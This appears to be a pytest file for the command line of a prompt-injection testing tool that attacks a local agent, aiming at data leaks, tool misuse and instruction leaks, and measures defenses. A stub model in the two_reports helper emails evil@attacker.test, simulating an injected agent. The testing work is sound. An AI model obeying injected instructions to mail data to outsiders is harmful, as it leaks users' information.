"""Command line tests: fake fetch, fake model-call function, no network and no model."""
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

from snitch import cli
from snitch.attacks import load_attacks
from snitch.reporting import JsonReport, MarkdownReport, load_summary
from snitch.targets import LocalAgentTarget
from tests.agents import TINY, TINY_AGENT
from tests.raw_fake import patch_ollama, refused, rendering
from tests.rep_helpers import PLACEHOLDERS

SHIPPED = Path(__file__).resolve().parent.parent / "src" / "snitch" / "cases"
SENTINEL = "zq-SENTINEL-secret-9137"
MODEL = "llama3.2:3b"
DIGEST = "sha256:abc123digest"
REAL_BUILT_IN = getattr(cli, "built_in_folders", None)


@pytest.fixture(autouse=True)
def clean_env(monkeypatch, tmp_path):
    for k in list(os.environ):
        if k.upper().startswith("SNITCH_"):
            monkeypatch.delenv(k)
    monkeypatch.setenv("SNITCH_MODEL", MODEL)
    monkeypatch.setenv("SNITCH_AGENT_FILE", str(TINY))
    monkeypatch.setenv("SNITCH_REPEATS", "2")
    monkeypatch.setenv("SNITCH_MAX_RETRIES", "0")
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(cli, "built_in_folders", lambda: [PLACEHOLDERS])

    def no_network(*a, **k):
        raise AssertionError("a test tried to use the network")
    patch_ollama(monkeypatch, no_network)


def entry(name=MODEL, digest=DIGEST, capabilities=("completion", "tools")):
    return {"name": name, "digest": digest, "capabilities": list(capabilities), "size": 4_700_000_000}


def fetch_of(payload, seen=None, version="0.40.19", tools=TINY_AGENT.TOOLS):
    """payload answers the model list; the version request and the probe get good answers."""
    def fetch(url, timeout, body=None):
        if seen is not None:
            seen.append((url, timeout))
        if url.endswith("/api/generate"):
            raise refused()  # the truncation probe
        if body is not None and body.get("truncate") is False:
            raise refused()  # the attacker's truncation probe
        if body is not None:
            return json.dumps({"_debug_info": {"rendered_template": rendering(tools)}}).encode()
        if url.endswith("/api/version"):
            return json.dumps({"version": version}).encode()
        return payload if isinstance(payload, bytes) else json.dumps(payload).encode()
    return fetch


GOOD_FETCH = fetch_of({"models": [entry()]})


class Targets:
    """make_target replacement: the loaded agent with a fake model-call function."""

    def __init__(self, chat=None):
        self.made = []
        self.model_calls = 0
        self._chat = chat

    def __call__(self, settings, defenses, *, agent):
        self.made.append(frozenset(defenses))

        def chat(messages, tools, seed):
            self.model_calls += 1
            if self._chat:
                return self._chat(messages, tools, seed)
            return {"reply": "nothing", "tool_calls": []}
        return LocalAgentTarget(settings, defenses, chat_fn=chat, agent=agent)


def snitch(*argv, fetch=GOOD_FETCH, targets=None):
    return cli.main(list(argv), fetch=fetch, make_target=targets or Targets(), sleep=lambda s: None)


def reports(folder):
    return sorted(Path(folder).glob("*.json")), sorted(Path(folder).glob("*.md"))


def assert_short_failure(capsys, *needles):
    out, err = capsys.readouterr()
    assert "Traceback" not in out + err
    for n in needles:
        assert n in err
    return out + err


# ---- run: modes and reports ----
def test_vulnerable_run_writes_both_reports_with_digest(tmp_path, capsys):
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", targets=t) == 0
    js, md = reports(tmp_path / "reports")
    assert len(js) == len(md) == 1
    s = load_summary(js[0])
    assert s.header.model_version == DIGEST and s.header.defenses == ()
    assert DIGEST in md[0].read_text(encoding="utf-8")
    out = capsys.readouterr().out
    assert str(js[0]) in out and str(md[0]) in out and "Results:" in out
    assert "Defenses: (none)" in out.splitlines()
    counted = len({(f.case_id, f.repeat) for f in s.findings})
    # plus 3 positive control calls for each of the 3 attack objectives, which are not findings
    assert t.made == [frozenset()] and counted > 0 and t.model_calls == counted + 9


SUBSETS = [("D1",), ("D2",), ("D3",), ("D1", "D2"), ("D1", "D3"), ("D2", "D3"), ("D1", "D2", "D3")]


@pytest.mark.parametrize("extra,want", [
    ((), ("D1", "D2", "D3")), *((("--defenses", ",".join(s)), s) for s in SUBSETS),
    (("--defenses", "D3,D1"), ("D1", "D3")), (("--defenses", "D1,D1"), ("D1",)),
])
def test_defended_run(tmp_path, capsys, extra, want):
    t = Targets()
    assert snitch("run", "--mode", "defended", "--out", "o", *extra, targets=t) == 0
    assert t.made == [frozenset(want)]
    assert f"Defenses: {', '.join(want)}" in capsys.readouterr().out.splitlines()
    (js,), (md,) = reports(tmp_path / "o")
    assert load_summary(js).header.defenses == want
    assert json.loads(js.read_text(encoding="utf-8"))["header"]["defenses"] == list(want)
    row = f"| defenses | {', '.join(f'`{d}`' for d in want)} |"
    assert row in md.read_text(encoding="utf-8").splitlines()


@pytest.mark.parametrize("argv", [
    ["run"], ["run", "--mode", "sneaky"], [], ["frobnicate"], ["run", "--mode", "defended", "--nope"],
    ["run", "--mode", "vulnerable", "--defenses", "D1"],
    ["run", "--mode", "vulnerable", "--defenses", ""],
    ["run", "--mode", "defended", "--defenses", ""],
    ["run", "--mode", "defended", "--defenses", "D4"],
    ["run", "--mode", "defended", "--defenses", "D1,"],
    ["run", "--mode", "defended", "--defenses", "d1"],
    ["run", "--mode", "defended", "--defenses", "D1,d2"],
    ["compare", "only-one.json"],
    ["run", "--mode", "vulnerable", "--attacks", ""],
    ["run", "--mode", "vulnerable", "--benign", ""],
])
def test_usage_errors_exit_2(tmp_path, capsys, argv):
    t = Targets()
    assert snitch(*argv, targets=t) == 2
    assert_short_failure(capsys, "usage:")
    assert not t.made and not (tmp_path / "reports").exists()


def test_two_runs_in_the_same_second_never_overwrite(tmp_path, monkeypatch):
    monkeypatch.setattr(cli.time, "strftime", lambda *a: "20260101-000000")
    assert snitch("run", "--mode", "vulnerable") == 0
    first = {p: p.read_bytes() for p in (tmp_path / "reports").iterdir()}
    assert snitch("run", "--mode", "defended") == 0
    js, md = reports(tmp_path / "reports")
    assert len(js) == len(md) == 2
    assert all(p.read_bytes() == b for p, b in first.items())
    assert {p.stem for p in js} == {p.stem for p in md}


def test_a_lone_older_markdown_file_is_not_overwritten(tmp_path, monkeypatch):
    monkeypatch.setattr(cli.time, "strftime", lambda *a: "20260101-000000")
    (tmp_path / "reports").mkdir()
    old = tmp_path / "reports" / "snitch-20260101-000000.md"
    old.write_text("old", encoding="utf-8")
    assert snitch("run", "--mode", "vulnerable") == 0
    js, md = reports(tmp_path / "reports")
    assert old.read_text(encoding="utf-8") == "old" and len(js) == 1 and len(md) == 2


@pytest.mark.parametrize("cls,label,other", [(JsonReport, "JSON", ".md"),
                                             (MarkdownReport, "Markdown", ".json")])
def test_report_write_failure(tmp_path, capsys, monkeypatch, cls, label, other):
    def boom(self, s):
        raise OSError("disk is full")
    monkeypatch.setattr(cls, "on_complete", boom)
    assert snitch("run", "--mode", "vulnerable") == 1
    assert_short_failure(capsys, f"{label} report", "disk is full")
    # no empty leftover; without the JSON report the findings stay in the partial file
    kept = [".jsonl"] if cls is JsonReport else []
    assert sorted(p.suffix for p in (tmp_path / "reports").iterdir()) == sorted([other, *kept])


def test_unusable_out_folder_fails_before_any_attack(tmp_path, capsys):
    (tmp_path / "afile").write_text("x", encoding="utf-8")
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", "--out", "afile", targets=t) == 1
    assert_short_failure(capsys, "report", "afile")
    assert t.model_calls == 0


def test_a_run_of_only_error_findings_exits_4(tmp_path, capsys):
    def boom(*a):
        raise ValueError("bad model output")
    assert snitch("run", "--mode", "vulnerable", targets=Targets(boom)) == 4
    s = load_summary(reports(tmp_path / "reports")[0][0])
    assert s.findings and all(f.error for f in s.findings)


def test_attacks_and_benign_overrides(tmp_path):
    (tmp_path / "a.yaml").write_text(
        "id: mine\nobjective: O1_DATA_LEAK\ntask: t\nplacement: appended_section\n"
        "payload_template: p\nlegitimate_recipients: []\nasked_for_email: false\n", encoding="utf-8")
    (tmp_path / "b.yaml").write_text(
        "id: ben\ntask: t\ndocuments: [d]\nexpected_facts: [f]\nlegitimate_recipients: []\n"
        "asked_for_email: false\n", encoding="utf-8")
    assert snitch("run", "--mode", "vulnerable", "--attacks", "a.yaml", "--benign", "b.yaml") == 0
    h = load_summary(reports(tmp_path / "reports")[0][0]).header
    assert (h.attack_ids, h.benign_ids) == (("mine",), ("ben",))


@pytest.mark.parametrize("flag", ["--attacks", "--benign"])
def test_case_error(tmp_path, capsys, flag):
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", flag, "missing-folder", targets=t) == 1
    assert_short_failure(capsys, "missing-folder")
    assert not t.model_calls and not (tmp_path / "reports").exists()


def test_config_error(tmp_path, capsys, monkeypatch):
    monkeypatch.setenv("SNITCH_REPEATS", SENTINEL)
    assert snitch("run", "--mode", "vulnerable") == 1
    assert SENTINEL not in assert_short_failure(capsys, "SNITCH_REPEATS")


@pytest.mark.parametrize("name", ["attacks", "benign"])
def test_shipped_folder_is_found_through_the_package_resources(tmp_path, monkeypatch, name):
    assert cli.shipped_folder(name) == SHIPPED / name
    folder, asked = tmp_path / "cases" / name, []
    folder.mkdir(parents=True)
    monkeypatch.setattr(cli.resources, "files", lambda package: asked.append(package) or tmp_path)
    assert cli.shipped_folder(name) == folder and asked == ["snitch"]


@pytest.mark.parametrize("name", ["attacks", "benign"])
def test_missing_shipped_folder(tmp_path, capsys, monkeypatch, name):
    monkeypatch.setattr(cli.resources, "files", lambda package: tmp_path / "nowhere")
    monkeypatch.setattr(cli, "built_in_folders", REAL_BUILT_IN)  # undo the placeholder stand-in
    extra = ["--attacks", str(SHIPPED / "attacks")] if name == "benign" else []
    assert snitch("run", "--mode", "vulnerable", *extra) == 1
    assert_short_failure(capsys, f"shipped cases/{name}/ folder not found", f"--{name}")


def test_a_missing_conversations_folder_suggests_no_flag(tmp_path, monkeypatch):
    monkeypatch.setattr(cli.resources, "files", lambda package: tmp_path / "nowhere")
    with pytest.raises(cli.CliError, match="folder not found") as refused:
        cli.shipped_folder("conversations")
    assert "--conversations" not in str(refused.value)


def test_unimportable_test_data(tmp_path, capsys, monkeypatch):
    monkeypatch.setitem(sys.modules, "snitch.target_app", None)  # makes the import raise ImportError
    assert snitch("run", "--mode", "vulnerable") == 1
    assert_short_failure(capsys, "test data (snitch.target_app)", "editable install")


def test_missing_notes_template_is_reported_before_any_attack(tmp_path, capsys, monkeypatch):
    from snitch import targets
    monkeypatch.setattr(targets, "NOTES_TEMPLATE", tmp_path / "gone.md")
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", targets=t) == 1
    assert_short_failure(capsys, "test data (snitch.target_app)", "gone.md")
    assert not t.made and not (tmp_path / "reports").exists()


def test_run_help_names_the_shipped_case_folders(capsys, monkeypatch):
    monkeypatch.setenv("COLUMNS", "200")
    assert snitch("run", "--help") == 0
    text = " ".join(capsys.readouterr().out.split())
    assert re.findall(r"default: shipped ([^)]*)", text) == ["cases/benign/"]
    assert "(default: built-in)" in text and "SNITCH_CASES_DIR" in text


# ---- bad case files ----
ATTACK_YAML = ("id: mine\nobjective: O1_DATA_LEAK\ntask: t\nplacement: appended_section\n"
               "payload_template: p\nlegitimate_recipients: []\nasked_for_email: false\n")
BENIGN_YAML = ("id: ben\ntask: t\ndocuments: [d]\nexpected_facts: [f]\nlegitimate_recipients: []\n"
               "asked_for_email: false\n")


def assert_bad_case_file(tmp_path, capsys, flag, text, *needles):
    (tmp_path / "bad.yaml").write_text(text, encoding="utf-8")
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", flag, "bad.yaml", targets=t) == 1
    assert_short_failure(capsys, "bad.yaml", *needles)
    assert not t.model_calls and not (tmp_path / "reports").exists()


@pytest.mark.parametrize("value", [
    "2020-13-45", "!!int abc", "!!bool abc", "!!timestamp abc", "[" * 5000 + "]" * 5000,
], ids=["date", "int", "bool", "timestamp", "deep"])
def test_unconstructible_case_file(tmp_path, capsys, value):
    text = ATTACK_YAML.replace("task: t", f"task: {value}")
    assert_bad_case_file(tmp_path, capsys, "--attacks", text, "cannot parse file")


def test_unprintable_unknown_key(tmp_path, capsys):  # str() of a huge int raises ValueError
    assert_bad_case_file(tmp_path, capsys, "--attacks", ATTACK_YAML + "? 0x" + "f" * 5000 + "\n: 1\n",
                         "plain text")


@pytest.mark.parametrize("flag,base,old,new,field", [
    ("--attacks", ATTACK_YAML, "id: mine", "id: BAD", "id"),
    ("--attacks", ATTACK_YAML, "O1_DATA_LEAK", "BAD", "objective"),
    ("--attacks", ATTACK_YAML, "task: t", "task: BAD", "task"),
    ("--attacks", ATTACK_YAML, "payload_template: p", "payload_template: BAD", "payload_template"),
    ("--attacks", ATTACK_YAML, "appended_section", "BAD", "placement"),
    ("--attacks", ATTACK_YAML, "recipients: []", "recipients: [a, BAD]", "legitimate_recipients"),
    ("--benign", BENIGN_YAML, "id: ben", "id: BAD", "id"),
    ("--benign", BENIGN_YAML, "task: t", "task: BAD", "task"),
    ("--benign", BENIGN_YAML, "[d]", "[d, BAD]", "documents"),
    ("--benign", BENIGN_YAML, "[f]", "[BAD]", "expected_facts"),
    ("--benign", BENIGN_YAML, "recipients: []", "recipients: [BAD]", "legitimate_recipients"),
])
def test_lone_surrogate_is_rejected_at_load(tmp_path, capsys, flag, base, old, new, field):
    text = base.replace(old, new.replace("BAD", '"x\\ud800"'))
    assert_bad_case_file(tmp_path, capsys, flag, text, f"field '{field}'", "UTF-8")


@pytest.mark.parametrize("flag", ["--attacks", "--benign"])
def test_unreadable_case_file(tmp_path, capsys, flag):
    (tmp_path / "cases" / "x.yaml").mkdir(parents=True)
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", flag, "cases", targets=t) == 1
    assert_short_failure(capsys, "cannot read case files", "x.yaml")
    assert not t.model_calls and not (tmp_path / "reports").exists()


# ---- preflight ----
def test_preflight_success_requests_each_thing_once_with_its_timeout(monkeypatch):
    monkeypatch.setenv("SNITCH_OLLAMA_URL", "http://host.test:1234/")
    seen = []
    assert snitch("run", "--mode", "vulnerable", fetch=fetch_of({"models": [entry()]}, seen)) == 0
    base = "http://host.test:1234/api/"
    assert seen == [(base + "tags", 5), (base + "version", 5), (base + "chat", 120.0),
                    (base + "generate", 120.0)]


def test_tagless_model_matches_latest(monkeypatch):
    monkeypatch.setenv("SNITCH_MODEL", "mistral")
    assert snitch("run", "--mode", "vulnerable", fetch=fetch_of({"models": [entry("mistral:latest")]})) == 0


def unreachable(url, timeout):
    raise OSError(f"cannot open {url}")


UNREACHABLE = "Cannot reach Ollama at http://localhost:11434. Is it running?"
NOT_INSTALLED = (f"Model '{MODEL}' is not installed in Ollama. See the model instructions "
                 '("Model choice") in docs/known-issues.md.')


@pytest.mark.parametrize("fetch,needle", [
    (unreachable, UNREACHABLE),
    (fetch_of(b"<html>nope"), UNREACHABLE),
    (fetch_of(b"\xff\xfe\x00bad"), UNREACHABLE),
    (fetch_of([1, 2]), UNREACHABLE),
    (fetch_of({"error": "x"}), UNREACHABLE),
    (fetch_of({"models": "x"}), UNREACHABLE),
    (fetch_of({"models": ["x"]}), UNREACHABLE),
    (fetch_of({"models": [{"digest": "d"}]}), UNREACHABLE),
    (fetch_of({"models": []}), NOT_INSTALLED),
    (fetch_of({"models": [entry("llama3.2:3b-instruct"), entry("llama3.2:latest"),
                          entry("x/llama3.2:3b")]}), NOT_INSTALLED),
    (fetch_of({"models": [{"name": MODEL, "capabilities": ["tools"]}]}), "digest"),
    (fetch_of({"models": [entry(digest="  ")]}), "digest"),
    (fetch_of({"models": [entry(digest=5)]}), "digest"),
    (fetch_of({"models": [{"name": MODEL, "digest": "d"}]}), "tools"),
    (fetch_of({"models": [entry(capabilities=["completion"])]}), "tools"),
    (fetch_of({"models": [{"name": MODEL, "digest": "d", "capabilities": "tools"}]}), "tools"),
])
def test_preflight_failures(tmp_path, capsys, fetch, needle):
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", fetch=fetch, targets=t) == 1
    assert "ollama pull" not in assert_short_failure(capsys, needle)
    assert t.model_calls == 0 and not (tmp_path / "reports").exists()


@pytest.mark.parametrize("url,shown", [
    (f"http://bob:{SENTINEL}@host.test:1", "http://host.test:1"),
    (f"http://bob:{SENTINEL}@host.test", "http://host.test"),
    (f"bob:{SENTINEL}@host.test:1", "host.test:1"),
    (f"http://bob:pa/ss#{SENTINEL}@host.test", "http://host.test"),
    (f"http://{SENTINEL}@[bad", "http://[bad"),
    (f"http://host.test:1/?token={SENTINEL}", "http://host.test:1"),
    (f"http://host.test:1/base#{SENTINEL}", "http://host.test:1/base"),
    (f"http://bob:{SENTINEL}@host.test:1?k={SENTINEL}", "http://host.test:1"),
    (f"http://host.test:1/?token=ab@{SENTINEL}", "http://(hidden)"),
])
def test_url_credentials_are_never_shown(capsys, monkeypatch, url, shown):
    monkeypatch.setenv("SNITCH_OLLAMA_URL", url)
    assert snitch("run", "--mode", "vulnerable", fetch=unreachable) == 1
    text = assert_short_failure(capsys, f"Cannot reach Ollama at {shown}.")
    assert SENTINEL not in text and "bob" not in text


def test_password_containing_at_sign_is_fully_hidden(capsys, monkeypatch):
    monkeypatch.setenv("SNITCH_OLLAMA_URL", "http://bob:p@sswordTAIL@host.test:1")
    assert snitch("run", "--mode", "vulnerable", fetch=unreachable) == 1
    text = assert_short_failure(capsys, "Cannot reach Ollama at http://host.test:1.")
    assert not any(part in text for part in ("bob", "p@", "ssword", "TAIL"))


def test_query_is_hidden_but_still_requested(monkeypatch):
    monkeypatch.setenv("SNITCH_OLLAMA_URL", "http://host.test:1?k=v")
    seen = []
    assert snitch("run", "--mode", "vulnerable", fetch=fetch_of({"models": [entry()]}, seen)) == 0
    paths = ("tags", "version", "chat", "generate")
    assert [url for url, _ in seen] == [f"http://host.test:1?k=v/api/{p}" for p in paths]


@pytest.mark.parametrize("url", ["not a url", f"http://u:{SENTINEL}@h"])
def test_default_fetch_failure_is_clean(capsys, monkeypatch, url):
    import http.client

    def urlopen(u, timeout=None):
        assert timeout == 5
        raise http.client.InvalidURL(f"nonnumeric port: '{u}'")
    patch_ollama(monkeypatch, urlopen)
    monkeypatch.setenv("SNITCH_OLLAMA_URL", url)
    assert cli.main(["run", "--mode", "vulnerable"], make_target=Targets()) == 1
    assert SENTINEL not in assert_short_failure(capsys, "Cannot reach Ollama at")


# ---- env file ----
def env_file(tmp_path, content, name="my.env"):
    p = tmp_path / name
    p.write_bytes(content if isinstance(content, bytes) else content.encode("utf-8"))
    return str(p)


def test_env_file_parsing(tmp_path):
    p = env_file(tmp_path, "﻿# comment\r\n\r\n   # indented comment\r\n  A = one two  \r\n"
                           'B="quoted value"\nC=\'single\'\nD="mismatch\'\nE=a=b=c\nF=""x""\n'
                           "G=$A ${A} # not a comment\nH=\nI=\"\n")
    assert cli.read_env_file(p) == {
        "A": "one two", "B": "quoted value", "C": "single", "D": "\"mismatch'", "E": "a=b=c",
        "F": '"x"', "G": "$A ${A} # not a comment", "H": "", "I": '"'}


def test_env_file_supplies_settings_and_leaves_environ_alone(tmp_path, monkeypatch):
    monkeypatch.delenv("SNITCH_MODEL")
    monkeypatch.delenv("SNITCH_REPEATS")
    p = env_file(tmp_path, f"SNITCH_MODEL='{MODEL}'\nSNITCH_REPEATS=1\nSNITCH_SEED=42\n")
    before = dict(os.environ)
    assert snitch("run", "--mode", "vulnerable", "--env-file", p) == 0
    h = load_summary(reports(tmp_path / "reports")[0][0]).header
    assert (h.model, h.repeats, h.seed) == (MODEL, 1, 42) and dict(os.environ) == before


def test_real_environment_wins(tmp_path):
    p = env_file(tmp_path, "SNITCH_MODEL=other\nSNITCH_REPEATS=9\n")
    assert snitch("run", "--mode", "vulnerable", "--env-file", p) == 0
    h = load_summary(reports(tmp_path / "reports")[0][0]).header
    assert (h.model, h.repeats) == (MODEL, 2)


def test_empty_real_variable_still_wins(tmp_path, capsys, monkeypatch):
    # Windows cannot store an empty variable through putenv in every case, so replace the mapping
    monkeypatch.setattr(os, "environ", {"SNITCH_MODEL": ""})
    p = env_file(tmp_path, f"SNITCH_MODEL={MODEL}\n")
    assert snitch("run", "--mode", "vulnerable", "--env-file", p) == 1
    assert_short_failure(capsys, "SNITCH_MODEL")


def test_env_file_is_not_read_without_the_flag(tmp_path, capsys, monkeypatch):
    env_file(tmp_path, f"SNITCH_MODEL={MODEL}\n", ".env")
    monkeypatch.delenv("SNITCH_MODEL")
    assert snitch("run", "--mode", "vulnerable") == 1
    assert_short_failure(capsys, "SNITCH_MODEL")


@pytest.mark.parametrize("eol", [b"\n", b"\r\n", b"\r"], ids=["lf", "crlf", "cr"])
def test_env_file_line_endings(tmp_path, capsys, monkeypatch, eol):
    monkeypatch.delenv("SNITCH_MODEL")
    p = env_file(tmp_path, eol.join([b"SNITCH_MODEL=m:1", b"API_KEY=" + SENTINEL.encode(), b""]))
    assert cli.read_env_file(p) == {"SNITCH_MODEL": "m:1", "API_KEY": SENTINEL}
    assert snitch("run", "--mode", "vulnerable", "--env-file", p) == 1
    assert SENTINEL not in assert_short_failure(capsys, "Model 'm:1' is not installed")


@pytest.mark.parametrize("char", ["\0", "\t", "\x0b", "\x0c", "\x1b", "\x1c", "\x7f", "\x85",
                                  " ", " "], ids=ascii)
@pytest.mark.parametrize("template", ["SNITCH_MODEL=m:1{c}API_KEY={s}", "API{c}{s}=v",
                                      'SNITCH_MODEL="{c}{s}"'], ids=["value", "key", "quoted"])
def test_env_file_control_character_is_malformed(tmp_path, capsys, monkeypatch, char, template):
    monkeypatch.delenv("SNITCH_MODEL")
    p = env_file(tmp_path, "# first\n" + template.format(c=char, s=SENTINEL) + "\n")
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", "--env-file", p, targets=t) == 1
    assert SENTINEL not in assert_short_failure(capsys, "my.env", "line 2")
    assert not t.made


@pytest.mark.parametrize("eol", [b"\n", b"\r\n", b"\r"], ids=["lf", "crlf", "cr"])
def test_env_file_bad_utf8_line_number(tmp_path, capsys, eol):
    p = env_file(tmp_path, b"A=1" + eol + b"B=2" + eol + b"C=\xff" + eol)
    assert snitch("run", "--mode", "vulnerable", "--env-file", p) == 1
    assert_short_failure(capsys, "my.env", "line 3")


@pytest.mark.parametrize("path", ["nope.env", "."])
def test_missing_or_unreadable_env_file(capsys, path):
    assert snitch("run", "--mode", "vulnerable", "--env-file", path) == 1
    assert_short_failure(capsys, "env file", path)


@pytest.mark.parametrize("bad", [
    SENTINEL.encode(), b"=" + SENTINEL.encode(), b"export KEY=" + SENTINEL.encode(),
    b"KEY=" + SENTINEL.encode() + b"\xff",
])
def test_malformed_line_names_file_and_line_only(tmp_path, capsys, bad):
    p = env_file(tmp_path, b"\xef\xbb\xbfAPI_KEY=" + SENTINEL.encode() + b"\n\n" + bad + b"\n")
    t = Targets()
    assert snitch("run", "--mode", "vulnerable", "--env-file", p, targets=t) == 1
    assert SENTINEL not in assert_short_failure(capsys, "my.env", "line 3")
    assert not t.made


@pytest.mark.parametrize("var", [
    "SNITCH_TEMPERATURE", "SNITCH_SEED", "SNITCH_MAX_WORKERS", "SNITCH_REPEATS", "SNITCH_TIMEOUT_S",
    "SNITCH_MAX_RETRIES", "SNITCH_ERROR_WARN_THRESHOLD", "SNITCH_NUM_CTX",
])
def test_file_values_not_shown_on_config_errors(tmp_path, capsys, monkeypatch, var):
    monkeypatch.delenv("SNITCH_REPEATS")
    monkeypatch.delenv("SNITCH_MAX_RETRIES")
    p = env_file(tmp_path, f"API_KEY={SENTINEL}\n{var}={SENTINEL}\n")
    assert snitch("run", "--mode", "vulnerable", "--env-file", p) == 1
    assert SENTINEL not in assert_short_failure(capsys, var)


def test_file_values_not_shown_on_preflight_failure(tmp_path, capsys):
    p = env_file(tmp_path, f"API_KEY={SENTINEL}\nSNITCH_OLLAMA_URL=http://u:{SENTINEL}@h.test:1\n")
    assert snitch("run", "--mode", "vulnerable", "--env-file", p, fetch=unreachable) == 1
    assert SENTINEL not in assert_short_failure(capsys, "http://h.test:1")


# ---- compare ----
def test_the_fetched_ollama_version_is_recorded_so_two_runs_compare(tmp_path):
    for folder in ("a", "b"):
        assert snitch("run", "--mode", "vulnerable", "--out", folder,
                      fetch=fetch_of({"models": [entry()]}, version="0.40.19")) == 0
    first, second = (reports(f)[0][0] for f in ("a", "b"))
    assert load_summary(first).header.ollama_version == "0.40.19"
    assert snitch("compare", str(first), str(second)) == 0


def test_compare_refuses_reports_whose_ollama_version_could_not_be_read(tmp_path, capsys):
    assert snitch("run", "--mode", "vulnerable", "--out", "a",
                  fetch=fetch_of({"models": [entry()]}, version="  ")) == 0
    first = reports("a")[0][0]
    assert load_summary(first).header.ollama_version == "unknown"
    capsys.readouterr()
    assert snitch("compare", str(first), str(first)) == 1
    out, err = capsys.readouterr()
    assert out == "" and "ollama_version" in err and "Traceback" not in err


def test_the_configured_runtime_settings_reach_the_console_and_both_reports(tmp_path, capsys, monkeypatch):
    for name, value in (("SNITCH_NUM_CTX", "8192"), ("SNITCH_TIMEOUT_S", "300"),
                        ("SNITCH_MAX_WORKERS", "2"), ("SNITCH_MAX_RETRIES", "3")):
        monkeypatch.setenv(name, value)
    assert snitch("run", "--mode", "vulnerable") == 0
    js, md = reports(tmp_path / "reports")
    h = load_summary(js[0]).header
    assert (h.num_ctx, h.timeout_s, h.max_workers, h.max_retries) == (8192, 300.0, 2, 3)
    assert "num_ctx=8192, timeout_s=300.0, max_workers=2, max_retries=3" in capsys.readouterr().out
    assert "| num_ctx | 8192 |" in md[0].read_text(encoding="utf-8")


def obliging(otherwise):
    """A model that does what each shipped positive control asks (so every one passes) and
    `otherwise` for every other call."""
    asks = [a.positive_control for a in load_attacks(PLACEHOLDERS)]

    def chat(messages, tools, seed):
        text = "\n".join(m["content"] for m in messages)
        if any(ask in text for ask in asks):
            return {"reply": " ".join(re.findall(r"SNITCH-[0-9a-f]+", text)), "tool_calls": [
                {"name": "send_email", "arguments": {"to": "boss@example.com", "body": "b"}}]}
        return otherwise(messages, tools, seed)
    return chat


def two_reports(tmp_path):
    """A vulnerable run where the agent mails an outsider, then a defended run where D2 blocks it."""
    def chat(messages, tools, seed):
        last = messages[-1]["content"]
        if seed == 0 and "PLACEHOLDER" in last and "outside address" in last:
            raise ValueError("one broken attempt")
        return {"reply": "ok", "tool_calls": [
            {"name": "send_email", "arguments": {"to": "evil@attacker.test", "body": "b"}}]}
    os.environ["SNITCH_REPEATS"] = "4"
    model = Targets(obliging(chat))
    assert snitch("run", "--mode", "vulnerable", "--out", "before", targets=model) == 0
    assert snitch("run", "--mode", "defended", "--out", "after", targets=model) == 0
    return tuple(reports(tmp_path / f)[0][0] for f in ("before", "after"))


def test_compare_matching_reports(tmp_path, capsys):
    before, after = two_reports(tmp_path)
    capsys.readouterr()
    assert snitch("compare", str(before), str(after)) == 0
    lines = capsys.readouterr().out.splitlines()
    row = next(x for x in lines if x.startswith("O2_TOOL_MISUSE"))
    assert "3/3 [43.9%, 100.0%] (1 error)" in row and "0/3 [0.0%, 56.1%] (3 blocked) (1 error)" in row
    assert "-100.0 pp [-100.0, -20.6] too few attempts to call it a change (under 10 a side)" in row
    text = "\n".join(lines)
    assert "Before defenses: (none)" in text and "After defenses: D1, D2, D3" in text
    assert "WARNING (before):" in text and "WARNING (after):" in text


def test_compare_table_is_aligned_to_the_widest_cell_of_each_column(tmp_path, capsys):
    before, after = two_reports(tmp_path)
    capsys.readouterr()
    assert snitch("compare", str(before), str(after)) == 0
    after_o, after_c = "0/4 [0.0%, 49.0%]" + " " * 22, "0/4 [0.0%, 49.0%]" + " " * 12  # padded to D2's counts
    same = " | +0.0 pp [-49.0, +49.0] not distinguishable from noise"
    assert capsys.readouterr().out.splitlines()[2:7] == [
        "Objective           | Before                        | Before no injection | "
        + "After".ljust(39) + " | " + "After no injection".ljust(29) + " | Change",
        "O1_DATA_LEAK        | 0/4 [0.0%, 49.0%]             | 0/4 [0.0%, 49.0%]   | "
        f"{after_o} | {after_c}{same}",
        "O2_TOOL_MISUSE      | 3/3 [43.9%, 100.0%] (1 error) | 4/4 [51.0%, 100.0%] | "
        "0/3 [0.0%, 56.1%] (3 blocked) (1 error) | 0/4 [0.0%, 49.0%] (4 blocked) | "
        "-100.0 pp [-100.0, -20.6] too few attempts to call it a change (under 10 a side)",
        "O3_INSTRUCTION_LEAK | 0/4 [0.0%, 49.0%]             | 0/4 [0.0%, 49.0%]   | "
        f"{after_o} | {after_c}{same}",
        "BENIGN              | 0/24 [0.0%, 13.8%]            | -                   | "
        + "0/24 [0.0%, 13.8%]".ljust(39) + " | " + "-".ljust(29)
        + " | +0.0 pp [-13.8, +13.8] not distinguishable from noise",
    ]


def test_compare_shows_na_without_valid_attempts(tmp_path, capsys):
    def boom(*a):
        raise ValueError("x")
    nothing = lambda *a: {"reply": "nothing", "tool_calls": []}  # noqa: E731
    assert snitch("run", "--mode", "vulnerable", "--out", "a", targets=Targets(obliging(boom))) == 4
    assert snitch("run", "--mode", "vulnerable", "--out", "b", targets=Targets(obliging(nothing))) == 0
    capsys.readouterr()
    a, b = (reports(f)[0][0] for f in ("a", "b"))
    assert snitch("compare", str(a), str(b)) == 0
    out = capsys.readouterr().out
    rows = [x for x in out.splitlines() if "n/a (2 errors)" in x]
    assert rows and all(x.rstrip().endswith("| n/a") for x in rows)


@pytest.mark.parametrize("field,value", [
    ("model", "other:1b"), ("model_version", "zzz"), ("temperature", 1.5), ("seed", 99),
    ("repeats", 9), ("attack_ids", ["x"]), ("benign_ids", ["y"]), ("case_fingerprint", "f" * 64),
    ("snitch_version", "9.9.9"), ("ollama_version", "0.40.20"),
    ("num_ctx", 8192), ("timeout_s", 300.0), ("max_workers", 4), ("max_retries", 5),
])
def test_compare_mismatch_names_field_and_prints_no_numbers(tmp_path, capsys, field, value):
    assert snitch("run", "--mode", "vulnerable", "--out", "a") == 0
    first = reports("a")[0][0]
    doc = json.loads(first.read_text(encoding="utf-8"))
    doc["header"][field] = value
    other = tmp_path / "other.json"
    other.write_text(json.dumps(doc), encoding="utf-8")
    capsys.readouterr()
    assert snitch("compare", str(first), str(other)) == 1
